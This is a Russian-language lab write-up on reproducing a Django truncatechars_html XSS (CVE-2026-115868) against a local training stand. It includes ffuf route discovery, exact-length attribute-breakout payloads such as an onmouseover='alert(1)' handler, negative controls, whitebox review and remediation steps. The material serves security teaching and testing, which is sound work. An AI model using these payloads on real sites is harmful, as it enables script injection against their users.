# LAB-12 — XSS через Django truncatechars_html (CVE-2026-115868)

## 1. Паспорт сценария

**Общая подготовка Kali, запуск изолированного overlay и тестовая сессия:** [KALI-QUICKSTART.md](KALI-QUICKSTART.md), разделы 1–4.

| Поле | Значение |
|---|---|
| ID | LAB-12 |
| Название | Django `truncatechars_html`: выход из HTML-атрибута при точном совпадении длины |
| Объект | Playlist Bridge, только ветка `broken`, vulnerable Compose overlay |
| CWE | CWE-79 — Improper Neutralization of Input During Web Page Generation (Cross-site Scripting) |
| CVE | CVE-2026-115868 — потенциальный XSS в `truncatechars_html` и `Truncator.chars(html=True)` |
| Затронутая версия стенда | Django 6.1.3 |
| Затронутые версии | Django 6.1 до 6.1.4; 6.0 до 6.0.11; 5.2 до 5.2.20. Неподдерживаемые старые ветки отдельно не оценивались |
| Исправленная версия | Django 6.1.4; для иных поддерживаемых веток — Django 6.0.11 и 5.2.20 либо более новые security releases |
| OWASP WSTG | WSTG v4.2: WSTG-INPV-01 — Testing for Reflected Cross Site Scripting |
| MITRE ATT&CK | Не назначается автоматически: факт attribute breakout не доказывает конкретную технику ATT&CK |
| CVSS | Upstream CVSS (CNA): 3.1 — 6.1 Medium (`CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`); CVSS 4.0 — 5.1 Medium. Django policy severity: moderate. Локальный fixture требует reader-сессию, поэтому upstream PR:N нельзя автоматически переносить на оценку стенда |
| Тип | Blackbox input testing → HTML-context analysis → Whitebox dependency review |
| Безопасность | Только loopback/host-only стенд, фиктивная reader-сессия, синтетический маркер; CI не исполняет JavaScript |

**Граница доказательства:** CVE затрагивает конкретный граничный случай в двух API: template filter `truncatechars_html` и `Truncator.chars(html=True)`. Текстовая часть, длина которой точно совпадает с лимитом усечения, может быть добавлена без HTML-экранирования. Условие воспроизведения — результат соответствующего API сохраняет статус `SafeString` и затем выводится в HTML-атрибут. LAB-12 моделирует уже очищенный текстовый HTML-фрагмент как `SafeString`; символы `<` и `>` отклоняются, поэтому fixture проверяет именно выход кавычки из атрибута, а не произвольную вставку HTML. Автоматический DAST использует безвредный `data-lab-xss` атрибут и подтверждает выход из контекста атрибута; он не запускает JavaScript и не доказывает кражу cookie или данных.

## 2. Цель и гипотеза

Цель — определить, может ли пользовательское значение, обработанное Django `truncatechars_html`, выйти из HTML-атрибута при точном совпадении длины текста и лимита.

- H1: runtime использует затронутую Django 6.1.3.
- H2: `truncatechars_html` получает контролируемое значение как `SafeString`, представляющий предварительно очищенный текстовый HTML-фрагмент.
- H3: длина текстовой части точно равна лимиту.
- H4: результат выводится в HTML-атрибут как безопасный HTML.
- H5: кавычка из значения становится границей нового атрибута.

Наличие только уязвимой версии не подтверждает H2–H5. Для положительного результата нужны HTTP-ответ с новым атрибутом и Whitebox-сопоставление фильтра с HTML-контекстом.

## 3. Предусловия и тестовые данные

1. Стенд запускается через compose.yaml + compose.vulnerable.yaml; порт 8001 должен быть привязан только к loopback/host-only. Команды запуска и проверки:

   ```bash
   docker compose -f compose.yaml -f compose.vulnerable.yaml up -d --build
   docker compose -f compose.yaml -f compose.vulnerable.yaml ps
   ```

2. Django установлен из requirements-vulnerable.txt; ожидаемая версия — 6.1.3. Проверка выполняется внутри web container:

   ```bash
   docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import django; print('DJANGO_VERSION=', django.get_version())"
   ```

3. Создана синтетическая учётная запись lab_dast_reader; cookie jar подготовлен по KALI-QUICKSTART. На Docker-хосте проверьте наличие пользователя без вывода пароля или session data:

   ```bash
   docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py shell -c "from django.contrib.auth import get_user_model; print('READER_EXISTS=', get_user_model().objects.filter(username='lab_dast_reader', is_active=True).exists())"
   ```

   На Kali проверьте наличие cookie jar и ограничьте его права:

   ```bash
   test -r reader.cookies
   chmod 600 reader.cookies
   ```

4. В запросах используется только фиксированный маркер длиной 18 символов. Проверить длину перед HTTP-запросом:

   ```bash
   python3 -c 'value = "x\" data-lab-xss=\"1"; print("PAYLOAD_LENGTH=", len(value)); assert len(value) == 18'
   ```

```text
x" data-lab-xss="1
```

Длина маркера — 18 символов. Параметр `limit=18` намеренно создаёт граничное условие CVE. В fixture текст передаётся фильтру как `SafeString`, чтобы результат сохранил safe-контекст при выводе в шаблон. Символы `<` и `>` отклоняются: fixture не принимает произвольную HTML-разметку. Маркер не содержит исполняемого JavaScript.

## 4. Инструменты

| Инструмент | Назначение |
|---|---|
| curl | Получение страницы, передача точного payload и сохранение ответа |
| grep | Проверка фактического HTML-фрагмента и версии Django |
| ffuf + SecLists | Ограниченный discovery уже обнаруженных путей, если маршрут не найден при обходе |
| WhatWeb / Nmap | Общий fingerprint и проверка локального HTTP-сервиса по процедуре KALI-QUICKSTART |
| Браузер Kali + DevTools | Проверка DOM-структуры и контекста атрибутов; JavaScript PoC — только локально |
| pip / Django shell | Whitebox-проверка версии и исправления |

Burp Suite (необязательно) и OWASP ZAP (необязательно) могут использоваться как дополнительные средства.

## 5. Blackbox-разведка и подтверждение гипотезы

### 3.0 Самостоятельное обнаружение HTTP-маршрута до проверки уязвимости

На этом этапе endpoint ещё неизвестен. Не копируйте путь из разделов эксплуатации и не отправляйте запросы на предполагаемый маршрут. Сначала соберите фактическую поверхность приложения: HTML-ссылки, form actions, подключённые ресурсы и результаты ограниченного content discovery. Весь поиск ниже ограничен локальным vulnerable overlay на TCP 8001.

```bash
curl -sS -D lab-recon-root.headers -o lab-recon-root.html http://127.0.0.1:8001/
head -n 1 lab-recon-root.headers
grep -Eo '(href|src|action)="[^"]+"' lab-recon-root.html | sort -u
curl -sS -D lab-recon-robots.headers -o lab-recon-robots.txt http://127.0.0.1:8001/robots.txt
curl -sS -D lab-recon-sitemap.headers -o lab-recon-sitemap.xml http://127.0.0.1:8001/sitemap.xml
printf '%s\n' '_lab' 'api' 'control' 'library' 'accounts' > lab-route-prefixes.txt
printf '%s\n' 'admin' 'redirect' 'csrf' 'idor' 'rce' 'cve' 'sqli' 'upload' > lab-route-groups.txt
printf '%s\n' 'change-state' 'playlists' 'evaluate' 'nltk-model' 'requests-redirect' 'mime' 'django-truncatechars-html' > lab-route-actions.txt
ffuf -w lab-route-prefixes.txt:P -w lab-route-groups.txt:G -u 'http://127.0.0.1:8001/P/G/' -mode clusterbomb -mc all -fc 404 -rate 5 -t 5 -of json -o lab-recon-two-level.json
ffuf -w lab-route-prefixes.txt:P -w lab-route-groups.txt:G -w lab-route-actions.txt:A -u 'http://127.0.0.1:8001/P/G/A/' -mode clusterbomb -mc all -fc 404 -rate 5 -t 5 -of json -o lab-recon-three-level.json
jq -r '.results[] | [.status, .url, .length] | @tsv' lab-recon-two-level.json lab-recon-three-level.json | sort -u
```

Сопоставьте найденные пути с назначением этой LAB по названию ресурса, форме, параметрам и HTTP-методу. Для каждой кандидатной страницы/формы выполните обычный пользовательский workflow в браузере Kali и подтвердите запрос в DevTools → Network; CLI-альтернатива — повторить только уже обнаруженный безопасный GET через `curl -i`. Если маршрут не появился в HTML, robots/sitemap, опубликованной API-схеме или результатах ffuf, это означает, что Blackbox discovery пока не установил его адрес: не подменяйте этот результат заранее известным URL. Зафиксируйте источник каждого обнаружения и только после подтверждения переходите к профильной проверке. Для закрытых/непубликуемых лабораторных маршрутов отдельно отметьте ограничение Blackbox и подтвердите фактическую регистрацию маршрута на Whitebox-этапе через Django URL resolver.

### 5.1 Найдите точку ввода и тип ответа

Откройте приложение в отдельном профиле браузера Kali под тестовой учётной записью. Просмотрите страницу и Network history, чтобы определить, какие ответы содержат пользовательские preview/summary. Затем проверьте доступность страницы LAB-12:

```bash
curl -sS -i --cookie reader.cookies \
  "http://127.0.0.1:8001/_lab/cve/django-truncatechars-html/"
```

Параметры:
- `-sS` отключает progress meter, но сохраняет сообщения об ошибках;
- `-i` включает HTTP status и headers;
- `--cookie reader.cookies` использует отдельную аутентифицированную сессию reader.

Ожидается HTTP 200 и HTML-страница. Если ответ перенаправляет на login, проверьте cookie jar и авторизацию; не считайте редирект подтверждением XSS.

### 5.2 Передайте точный граничный payload

```bash
curl -sS --get --cookie reader.cookies \
  --data-urlencode 'text=x" data-lab-xss="1' \
  --data-urlencode 'limit=18' \
  "http://127.0.0.1:8001/_lab/cve/django-truncatechars-html/" \
  -o lab12-response.html

grep -F '<div id="lab-preview" data-preview="x" data-lab-xss="1">' lab12-response.html
grep -F 'data-django-version="6.1.3"' lab12-response.html
```

Разбор:
- `--get` помещает параметры в query string;
- `--data-urlencode` кодирует кавычки и пробелы, не меняя логическое значение;
- `-o` сохраняет HTTP body в файл для анализа;
- `grep -F` ищет буквальную строку, а не регулярное выражение.

**Ожидаемое поведение уязвимой версии:** значение после обработки содержит соседний атрибут `data-lab-xss="1"`. Исходная кавычка из пользовательского текста закрыла `data-preview`. В body также указана версия Django 6.1.3.

**Отрицательный контроль:** обычный текст не должен создавать дополнительный атрибут:

```bash
curl -sS --get --cookie reader.cookies \
  --data-urlencode 'text=ordinary-preview' \
  --data-urlencode 'limit=18' \
  "http://127.0.0.1:8001/_lab/cve/django-truncatechars-html/" \
  -o lab12-control.html

grep -F '<div id="lab-preview" data-preview="ordinary-preview">' lab12-control.html
if grep -Fq 'data-lab-xss="1"' lab12-control.html; then
  echo 'Unexpected marker in negative control' >&2
  exit 1
fi
```

Отсутствие маркера в отрицательном контроле и его появление только в граничном запросе помогает исключить ложное срабатывание из-за статической разметки шаблона.

### 5.2b Проверьте второй API Django — Truncator.chars(html=True)

Официальное описание CVE включает не только template filter, но и публичный метод `django.utils.text.Truncator.chars()` с `html=True`. Повторите тот же тест, явно выбрав `method=truncator`:

```bash
curl -sS --get --cookie reader.cookies \\
  --data-urlencode 'text=x" data-lab-xss="1' \\
  --data-urlencode 'limit=18' \\
  --data-urlencode 'method=truncator' \\
  "http://127.0.0.1:8001/_lab/cve/django-truncatechars-html/" \\
  -o lab12-truncator-response.html

grep -F '<div id="lab-preview" data-preview="x" data-lab-xss="1">' lab12-truncator-response.html
grep -F 'data-django-version="6.1.3"' lab12-truncator-response.html
```

Параметр `method=truncator` вызывает `Truncator(value).chars(limit, html=True)`. Поскольку метод возвращает HTML-aware строку, изолированная fixture явно передаёт результат через `mark_safe`, моделируя небезопасное доверие вызывающего к этому результату, а шаблон выводит его в HTML-атрибут без дополнительного фильтра. Ожидается тот же инертный sibling-атрибут. Для отрицательного контроля используйте `text=ordinary-preview` и ожидайте отсутствие `data-lab-xss`.

### 5.3 Проверка DOM и фактическое выполнение XSS

Откройте страницу в браузере Kali после входа как `lab_dast_reader`. В DevTools → Elements проверьте элемент `#lab-preview`. Для фактического browser PoC используется инертный по воздействию обработчик `alert(1)`: он только показывает диалог и не читает/передаёт данные.

Проверьте обе уязвимые точки входа Django. Строка имеет ровно 24 символа, поэтому `limit=24` воспроизводит граничный случай без изменения payload:

```bash
curl -sS --get --cookie reader.cookies --data-urlencode 'text=x" onmouseover="alert(1)' --data-urlencode 'limit=24' --data-urlencode 'method=filter' http://127.0.0.1:8001/_lab/cve/django-truncatechars-html/ -o lab12-xss-filter.html
grep -F 'data-preview="x" onmouseover="alert(1)"' lab12-xss-filter.html
curl -sS --get --cookie reader.cookies --data-urlencode 'text=x" onmouseover="alert(1)' --data-urlencode 'limit=24' --data-urlencode 'method=truncator' http://127.0.0.1:8001/_lab/cve/django-truncatechars-html/ -o lab12-xss-truncator.html
grep -F 'data-preview="x" onmouseover="alert(1)"' lab12-xss-truncator.html
python3 - <<'PY'
from urllib.parse import urlencode
payload = 'x" onmouseover="alert(1)'
assert len(payload) == 24
base = "http://127.0.0.1:8001/_lab/cve/django-truncatechars-html/"
for method in ("filter", "truncator"):
    print(base + "?" + urlencode({"text": payload, "limit": 24, "method": method}))
PY
```

Скопируйте выведенные URL в тот же браузерный профиль, где выполнен вход как `lab_dast_reader`. Для каждого URL наведите указатель на блок Preview. Ожидается JavaScript alert. DevTools → Network должен показать запрос к локальному origin и ответ HTML; Elements должен содержать отдельный атрибут `onmouseover="alert(1)"`. Сохраните два HTML-файла, скриншоты диалогов и HAR с удалёнными cookie values.

Если alert(1) не появляется, не объявляйте JavaScript execution: сохраните фактический HTML, проверьте точную длину payload, версию Django, reader session и выбранный `method`. Не переносите payload на внешние сайты и не добавляйте код для чтения/отправки cookie, токенов или содержимого других страниц.

### Командный сценарий: разведка и проверка версии Django

```bash
curl -sS -i http://127.0.0.1:8001/
curl -sS http://127.0.0.1:8001/ | grep -Ein 'preview|truncate|description|comment|title'
```

**Пояснение каждой команды:**

- `curl -sS -i http://127.0.0.1:8001/` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/`. `-sS` скрывает progress meter и сохраняет сообщения об ошибках; `-i` показывает status и headers.
- `curl -sS http://127.0.0.1:8001/ | grep -Ein 'preview|truncate|description|comment|title'` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/`. `-sS` скрывает progress meter и сохраняет сообщения об ошибках.


Изолированный endpoint проверяет два upstream API Django. Он не доказывает, что пользовательский preview приложения вызывает эти API.

На Docker-хосте:

```powershell
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import django; print('Django:', django.get_version())"
```

**Пояснение каждой команды:**

- `docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import django; print('Django:', django.get_version())"` — Команда управляет Compose-профилем. `-f` выбирает базовый Compose и vulnerable overlay; `exec` запускает команду в работающем контейнере.




### Командный сценарий: HTTP-проверка template filter

```bash
curl -sS --get --cookie reader.cookies --data-urlencode 'text=x" data-lab-xss="1' --data-urlencode 'limit=18' http://127.0.0.1:8001/_lab/cve/django-truncatechars-html/ -o lab12-filter.html
grep -F '<div id="lab-preview" data-preview="x" data-lab-xss="1">' lab12-filter.html
```

**Пояснение каждой команды:**

- `curl -sS --get --cookie reader.cookies --data-urlencode 'text=x" data-lab-xss="1' --data-urlencode 'limit=18' http://127.0.0.1:8001/_lab/cve/django-truncatechars-html/ -o lab12-filter.html` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/_lab/cve/django-truncatechars-html/`. `-sS` скрывает progress meter и сохраняет сообщения об ошибках; `-o` сохраняет response body; `--data-urlencode` кодирует параметр; `--get` помещает параметры в query string.
- `grep -F '<div id="lab-preview" data-preview="x" data-lab-xss="1">' lab12-filter.html` — `grep` проверяет наличие точного HTML/текстового маркера; `-F` ищет буквальную строку, `-i` игнорирует регистр, `-n` выводит номера строк.




### Командный сценарий: HTTP-проверка Truncator.chars(html=True)

```bash
curl -sS --get --cookie reader.cookies --data-urlencode 'text=x" data-lab-xss="1' --data-urlencode 'limit=18' --data-urlencode 'method=truncator' http://127.0.0.1:8001/_lab/cve/django-truncatechars-html/ -o lab12-truncator.html
grep -F '<div id="lab-preview" data-preview="x" data-lab-xss="1">' lab12-truncator.html
sha256sum lab12-filter.html lab12-truncator.html
```

**Пояснение каждой команды:**

- `curl -sS --get --cookie reader.cookies --data-urlencode 'text=x" data-lab-xss="1' --data-urlencode 'limit=18' --data-urlencode 'method=truncator' http://127.0.0.1:8001/_lab/cve/django-truncatechars-html/ -o lab12-truncator.html` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/_lab/cve/django-truncatechars-html/`. `-sS` скрывает progress meter и сохраняет сообщения об ошибках; `-o` сохраняет response body; `--data-urlencode` кодирует параметр; `--get` помещает параметры в query string.
- `grep -F '<div id="lab-preview" data-preview="x" data-lab-xss="1">' lab12-truncator.html` — `grep` проверяет наличие точного HTML/текстового маркера; `-F` ищет буквальную строку, `-i` игнорирует регистр, `-n` выводит номера строк.
- `sha256sum lab12-filter.html lab12-truncator.html` — `sha256sum` вычисляет SHA-256 сохранённых доказательств.


Оба ответа на уязвимой версии должны содержать отдельный атрибут `data-lab-xss="1"`. Это inert DOM marker, не выполнение JavaScript. `Truncator.chars(html=True)` возвращает обычную строку; fixture отдельно применяет `mark_safe`, моделируя ошибочное доверие вызывающего к HTML-aware результату.


### 5.4 Эксплуатация уязвимости в Blackbox

На локальном стенде передайте точную граничную строку, которая закрывает атрибут `data-preview` и создаёт инертный sibling-атрибут. Это подтверждает HTML attribute breakout без запуска JavaScript.

```bash
curl -sS --get --cookie reader.cookies --data-urlencode 'text=x" data-lab-xss="1' --data-urlencode 'limit=18' http://127.0.0.1:8001/_lab/cve/django-truncatechars-html/ -o lab12-exploit.html
grep -F '<div id="lab-preview" data-preview="x" data-lab-xss="1">' lab12-exploit.html
grep -F 'data-django-version="6.1.3"' lab12-exploit.html
```

Для подтверждения браузерного исполнения допустим только отдельный безвредный `alert(1)` в изолированном origin LAB; не используйте payload для чтения cookies, localStorage или отправки данных. Если JavaScript не запускался, классифицируйте результат как подтверждённый attribute breakout / потенциальный XSS, а не как доказанное выполнение скрипта.

## 6. Whitebox-анализ

1. Проверьте версию в контейнере:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c 'import django; print(django.get_version())'
```

**Пояснение каждой команды:**

- `docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c 'import django; print(django.get_version())'` — Команда управляет Compose-профилем. `-f` выбирает базовый Compose и vulnerable overlay; `exec` запускает команду в работающем контейнере.


2. Проверьте использование фильтра и контекст шаблона:

```bash
grep -n -A35 -B5 'def insecure_django_truncatechars_html' transfer/vulnerable_views.py
grep -n 'mark_safe' transfer/vulnerable_views.py
grep -n 'truncatechars_html' transfer/templates/transfer/lab12_django_truncatechars_html.html
grep -n 'Truncator(value).chars(limit, html=True)' transfer/vulnerable_views.py
grep -n 'data-preview' transfer/templates/transfer/lab12_django_truncatechars_html.html
grep -n 'Django==6.1.3' requirements-vulnerable.txt
```

**Пояснение каждой команды:**

- `grep -n -A35 -B5 'def insecure_django_truncatechars_html' transfer/vulnerable_views.py` — `grep` проверяет наличие точного HTML/текстового маркера; `-F` ищет буквальную строку, `-i` игнорирует регистр, `-n` выводит номера строк.
- `grep -n 'mark_safe' transfer/vulnerable_views.py` — `grep` проверяет наличие точного HTML/текстового маркера; `-F` ищет буквальную строку, `-i` игнорирует регистр, `-n` выводит номера строк.
- `grep -n 'truncatechars_html' transfer/templates/transfer/lab12_django_truncatechars_html.html` — `grep` проверяет наличие точного HTML/текстового маркера; `-F` ищет буквальную строку, `-i` игнорирует регистр, `-n` выводит номера строк.
- `grep -n 'Truncator(value).chars(limit, html=True)' transfer/vulnerable_views.py` — `grep` проверяет наличие точного HTML/текстового маркера; `-F` ищет буквальную строку, `-i` игнорирует регистр, `-n` выводит номера строк.
- `grep -n 'data-preview' transfer/templates/transfer/lab12_django_truncatechars_html.html` — `grep` проверяет наличие точного HTML/текстового маркера; `-F` ищет буквальную строку, `-i` игнорирует регистр, `-n` выводит номера строк.
- `grep -n 'Django==6.1.3' requirements-vulnerable.txt` — `grep` проверяет наличие точного HTML/текстового маркера; `-F` ищет буквальную строку, `-i` игнорирует регистр, `-n` выводит номера строк.


3. Обратите внимание на mark_safe(value) в view и truncatechars_html в шаблоне: это воспроизводит штатный путь Django template filter. Фильтр помечен is_safe=True, поэтому safe-вход сохраняет статус safe при выводе. Команда показывает точную реализацию view и template filter:

   ```bash
   grep -n -A 45 -B 8 'def insecure_django_truncatechars_html' transfer/vulnerable_views.py
   grep -n -C 3 'mark_safe\\|truncatechars_html\\|data-preview' transfer/vulnerable_views.py transfer/templates/transfer/lab12_django_truncatechars_html.html
   ```

   В реальном приложении нельзя применять mark_safe к произвольному пользовательскому вводу; здесь вход ограничен текстом без угловых скобок, чтобы изолировать CVE-предусловие.

4. Сопоставьте поведение с официальным исправлением: Django изменил финальную ветку Truncator.chars(), чтобы экранировать chunk, который точно заполняет оставшуюся длину. Команды сохраняют фактическую версию пакета и исходный метод для сравнения:

   ```bash
   docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import inspect; from django.utils.text import Truncator; print(inspect.getsource(Truncator.chars))"
   docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -m pip show Django
   ```

   Исправление для ветки Django 6.1 вошло в 6.1.4. В данном стенде намеренно закреплена версия 6.1.3 только в vulnerable overlay; сверяйте именно фактический код установленного пакета и официальный advisory.

## 7. Влияние и классификация

- **CWE-79:** недостаточная нейтрализация пользовательского ввода при формировании HTML.
- **CVE-2026-115868:** уязвимость Django `truncatechars_html` / `Truncator.chars(html=True)` при точном совпадении длины и выводе в HTML-атрибут.
- **Конфиденциальность:** потенциальный доступ к данным, отображаемым в origin приложения, зависит от реального браузерного контекста и ограничений cookie.
- **Целостность:** потенциальное выполнение JavaScript от имени origin при достижении уязвимого HTML-контекста.
- **Доступность:** в рамках данного PoC не проверяется.
- **Границы:** fixture ограничивает ввод текстом без `<`/`>` и передаёт его как `SafeString`, моделируя предварительно очищенный HTML-фрагмент. CI доказывает HTTP attribute breakout инертным маркером. Браузерный alert, кража сессии и эксфильтрация не заявляются без отдельного ручного доказательства.

## 8. Рекомендации по устранению

Обновите Django до 6.1.4 или более новой поддерживаемой security-версии; для веток 6.0 и 5.2 используйте исправленные patch releases 6.0.11 и 5.2.20 соответственно либо более новые security releases. Не закрепляйте уязвимую версию в production manifest. В приложении не выводите пользовательский результат `truncatechars_html` в HTML-атрибуты: используйте обычное текстовое содержимое с автоэкранированием либо отдельную строгую схему атрибутов. Не применяйте `mark_safe` к недоверенному тексту. Сохраняйте регрессионный тест на точную длину и проверяйте как граничный ввод, так и обычный preview.

Для временного retest на локальном vulnerable overlay обновите только Django в контейнере до исправленной версии:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web \
  python -m pip install --no-deps 'Django==6.1.4'
docker compose -f compose.yaml -f compose.vulnerable.yaml restart web
```

**Пояснение каждой команды:**

- `docker compose -f compose.yaml -f compose.vulnerable.yaml exec web  python -m pip install --no-deps 'Django==6.1.4'` — Команда управляет Compose-профилем. `-f` выбирает базовый Compose и vulnerable overlay; `exec` запускает команду в работающем контейнере.
- `docker compose -f compose.yaml -f compose.vulnerable.yaml restart web` — Команда управляет Compose-профилем. `-f` выбирает базовый Compose и vulnerable overlay.


После перезапуска повторите запрос из раздела 5.2. Ожидается, что кавычки в значении будут представлены как `&quot;`, а `data-lab-xss` больше не будет отдельным DOM-атрибутом. Затем проверьте штатный preview и обычные страницы приложения. Для возврата к воспроизводимому уязвимому состоянию пересоздайте overlay с build:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml down
docker compose -f compose.yaml -f compose.vulnerable.yaml up -d --build
```

**Пояснение каждой команды:**

- `docker compose -f compose.yaml -f compose.vulnerable.yaml down` — Команда управляет Compose-профилем. `-f` выбирает базовый Compose и vulnerable overlay; `down` останавливает лабораторный профиль.
- `docker compose -f compose.yaml -f compose.vulnerable.yaml up -d --build` — Команда управляет Compose-профилем. `-f` выбирает базовый Compose и vulnerable overlay; `up` запускает сервисы; `--build` пересобирает образы.


Эта операция пересоздаёт лабораторное окружение; используйте только отдельную тестовую базу и synthetic data.

## 9. Ретест и критерии закрытия

- [ ] На Django 6.1.3 точный 18-символьный маркер создаёт дополнительный HTML-атрибут через template filter.
- [ ] Тот же маркер создаёт дополнительный HTML-атрибут через `Truncator.chars(html=True)`.
- [ ] Обычный текст не создаёт дополнительный атрибут в обоих режимах.
- [ ] В браузере проверено, является ли результат исполняемым XSS в фактическом DOM-контексте; если проверка не проводилась, это явно указано.
- [ ] После обновления до Django 6.1.4 кавычки экранируются, отдельный атрибут отсутствует.
- [ ] Обычный preview продолжает отображаться штатно.
- [ ] Зафиксированы версии Django, commit стенда, запросы/ответы и SHA-256 обезличенных доказательств.

Закрытие LAB допускается только после фактического исправленного retest. Успешный CI на уязвимой версии подтверждает воспроизводимость дефекта, а не его устранение.

### Командный сценарий: retest исправленной версии

```powershell
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python scripts/security/verify_lab12_fixed_django.py
curl.exe -sS -i --get --data-urlencode 'text=x" data-lab-xss="1' --data-urlencode 'limit=18' http://127.0.0.1:8000/_lab/cve/django-truncatechars-html/
```

**Пояснение каждой команды:**

- `docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python scripts/security/verify_lab12_fixed_django.py` — Команда управляет Compose-профилем. `-f` выбирает базовый Compose и vulnerable overlay; `exec` запускает команду в работающем контейнере.
- `curl.exe -sS -i --get --data-urlencode 'text=x" data-lab-xss="1' --data-urlencode 'limit=18' http://127.0.0.1:8000/_lab/cve/django-truncatechars-html/` — Отправляет HTTP-запрос на `http://127.0.0.1:8000/_lab/cve/django-truncatechars-html/`. `-sS` скрывает progress meter и сохраняет сообщения об ошибках; `-i` показывает status и headers; `--data-urlencode` кодирует параметр; `--get` помещает параметры в query string.


Проверка должна подтвердить исправленную upstream-версию и отсутствие sibling-атрибута в обоих режимах. HTTP 404 на защищённом профиле подтверждает только изоляцию учебного маршрута.


## 10. Паспорт тест-кейса

### Сбор данных и заполнение паспорта по фактическому прогону

На Docker-хосте из корня checkout выполните:

```powershell
git branch --show-current
git rev-parse HEAD
Get-Date -Format o
docker compose -f compose.yaml -f compose.vulnerable.yaml ps
```

`git branch --show-current` фиксирует ветку (ожидается `broken`); `git rev-parse HEAD` даёт commit SHA для поля «Объект / версия»; `Get-Date -Format o` фиксирует дату/часовой пояс; `docker compose ... ps` подтверждает состояние сервисов. В Kali из каталога с доказательствами выполните:

```bash
sha256sum lab12-filter.html lab12-truncator.html
```

`sha256sum` вычисляет хэш каждого сохранённого HTTP-артефакта. В паспорт перенесите точные URL/методы из команд, ожидаемый результат — из критерия этого LAB, фактический — только из полученных ответов, а статус «подтверждено» ставьте лишь после положительного и отрицательного контроля. В «Доказательства» укажите имена файлов, SHA-256 и timestamp; cookie jars, пароли и секреты не прикладывайте. CVSS не выводите автоматически из CWE/CVE: до оценки фактического воздействия используйте NOT_SCORED.



| Поле | Значение |
|---|---|
| ID | TC-LAB-12-01 |
| CWE / CVE | CWE-79 / CVE-2026-115868 |
| Объект | `/_lab/cve/django-truncatechars-html/` |
| Метод | GET |
| Роль | Аутентифицированный синтетический reader |
| Предусловия | Django 6.1.3; text length = limit; вывод результата `truncatechars_html` или `Truncator.chars(html=True)` в HTML-атрибут |
| CVSS | Upstream CVSS: 6.1 (3.1), 5.1 (4.0); локальный fixture отдельно не пересчитывался, поскольку требует reader-сессию |
| Инструменты | Kali Linux, curl, grep, браузер DevTools, Django shell |
| Положительное доказательство | HTTP 200 и отдельный `data-lab-xss="1"` через оба API: template filter и `Truncator.chars(html=True)` |
| Отрицательный контроль | Обычный текст без дополнительного атрибута для обоих API |
| Фактический результат CI | Run #2681: 937 tests passed, 167 subtests passed; targeted Kali LAB DAST produced 10 findings. LAB-12 positive HTTP 200 and ordinary-text control HTTP 200. Artifact: `broken-lab-dast-evidence.zip`; CI uses inert marker only |
| Исправление | Django 6.1.4+ и отказ от вывода недоверенного safe HTML в атрибуты |
| Retest | Экранированные кавычки, отсутствие соседнего атрибута, штатный preview |
| Статус | Unit tests и targeted Kali DAST подтверждены в run #2681. Full authenticated OWASP ZAP завершился успешно: 119 PASS, 0 FAIL, 0 WARN, 1 INFO; ZAP SARIF содержит 0 findings. Ручной browser PoC и retest на исправленной версии на момент этого run не проводились; для patched retest добавлена отдельная CI-проверка `lab12-patched-regression` на Django 6.1.4. |


## 11. Источники

- [Django security release от 2 декабря 2026 года: CVE-2026-115868](https://www.djangoproject.com/weblog/2026/dec/02/security-releases/) — описание затронутого фильтра, условия XSS, severity moderate и исправленные patch releases.
- [CVE record CVE-2026-115868](https://www.cve.org/CVERecord?id=CVE-2026-115868) — CNA CVSS metrics: 6.1 (CVSS 3.1) и 5.1 (CVSS 4.0); vector и оценка относятся к upstream CVE, а не к локальному reader-only fixture.
- [Официальный patch Django 6.1 для CVE-2026-115868](https://github.com/django/django/commit/7cf220a2486a7c5944893818bad9a6bbaebc48df) — экранирование финального text chunk и регрессионный тест.

## Очистка локальных evidence-файлов

Удалите локальные HTML-ответы и discovery wordlists после фиксации evidence. Общий cookie jar не удаляйте:

```bash
rm -f lab-recon-root.headers lab-recon-root.html lab-recon-robots.headers lab-recon-robots.txt lab-recon-sitemap.headers lab-recon-sitemap.xml lab-recon-two-level.json lab-recon-three-level.json lab-route-prefixes.txt lab-route-groups.txt lab-route-actions.txt lab12-response.html lab12-control.html lab12-truncator-response.html lab12-filter.html lab12-truncator.html lab12-exploit.html
```
